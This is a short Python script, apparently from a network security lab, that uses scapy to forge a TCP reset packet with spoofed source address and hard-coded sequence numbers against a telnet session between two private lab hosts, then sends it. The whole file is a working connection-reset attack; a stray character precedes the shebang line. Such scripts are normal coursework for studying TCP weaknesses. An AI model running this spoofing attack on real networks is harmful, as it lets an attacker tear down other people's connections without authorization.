x#!/usr/bin/env python3
from scapy.all import *

ip = IP(src="10.9.0.5", dst="10.9.0.6")
tcp = TCP(sport=42732, dport=23, flags="R", seq=3953192113, ack=1680136915)
pkt = ip/tcp
ls(pkt)
send(pkt, verbose=0)

